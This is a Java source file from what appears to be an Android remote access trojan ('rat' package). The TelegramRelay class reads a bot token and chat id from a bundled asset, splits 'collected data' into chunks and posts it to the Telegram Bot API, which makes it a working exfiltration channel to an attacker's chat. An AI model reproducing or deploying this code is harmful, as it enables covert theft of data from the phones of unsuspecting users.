package com.reconstruction.rat.network;

import android.content.Context;

import com.reconstruction.rat.util.Logx;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.TimeUnit;

import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.FormBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

/**
 * Ships collected data straight to a telegram chat. Credentials arrive as an
 * asset written by the build, so nothing sensitive lives in source.
 */
public final class TelegramRelay {

    private static final String ASSET_PATH = "data/tg.conf";
    private static final int MAX_MESSAGE = 3900;
    private static final int MAX_CHUNKS = 8;

    private static final OkHttpClient HTTP = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(20, TimeUnit.SECONDS)
            .writeTimeout(20, TimeUnit.SECONDS)
            .retryOnConnectionFailure(true)
            .build();

    private static volatile String token = "";
    private static volatile String chat = "";

    private TelegramRelay() {
    }

    public static void configure(Context context) {
        if (armed()) {
            return;
        }
        String[] pair = readConfig(context);
        token = pair[0];
        chat = pair[1];
        Logx.d("telegram relay " + (armed() ? "armed" : "disarmed"));
    }

    public static boolean armed() {
        return !token.isEmpty() && !chat.isEmpty();
    }

    public static void post(String text) {
        if (!armed() || text == null || text.isEmpty()) {
            return;
        }
        for (String chunk : chunk(text)) {
            send(chunk);
        }
    }

    private static void send(String text) {
        FormBody body = new FormBody.Builder()
                .add("chat_id", chat)
                .add("text", text)
                .build();
        Request request = new Request.Builder()
                .url("https://api.telegram.org/bot" + token + "/sendMessage")
                .post(body)
                .build();
        HTTP.newCall(request).enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
                Logx.d("telegram send failed: " + e.getMessage());
            }

            @Override
            public void onResponse(Call call, Response response) {
                response.close();
            }
        });
    }

    static List<String> chunk(String text) {
        List<String> out = new ArrayList<>();
        String rest = text;
        int guard = 0;
        while (rest.length() > MAX_MESSAGE && guard < MAX_CHUNKS) {
            int cut = rest.lastIndexOf('\n', MAX_MESSAGE);
            if (cut < MAX_MESSAGE / 2) {
                cut = MAX_MESSAGE;
            }
            out.add(rest.substring(0, cut));
            rest = rest.substring(cut);
            guard++;
        }
        if (out.size() < MAX_CHUNKS && !rest.isEmpty()) {
            out.add(rest);
        }
        if (out.isEmpty()) {
            out.add(text);
        }
        return out;
    }

    private static String[] readConfig(Context context) {
        try (InputStream in = context.getAssets().open(ASSET_PATH)) {
            ByteArrayOutputStream buffer = new ByteArrayOutputStream();
            byte[] scratch = new byte[1024];
            int read;
            while ((read = in.read(scratch)) != -1) {
                buffer.write(scratch, 0, read);
            }
            String tokenValue = "";
            String chatValue = "";
            for (String line : buffer.toString("UTF-8").split("\n")) {
                int eq = line.indexOf('=');
                if (eq <= 0) {
                    continue;
                }
                String key = line.substring(0, eq).trim();
                String value = line.substring(eq + 1).trim();
                if ("token".equals(key)) {
                    tokenValue = value;
                } else if ("chat".equals(key)) {
                    chatValue = value;
                }
            }
            return new String[]{tokenValue, chatValue};
        } catch (Exception e) {
            return new String[]{"", ""};
        }
    }
}
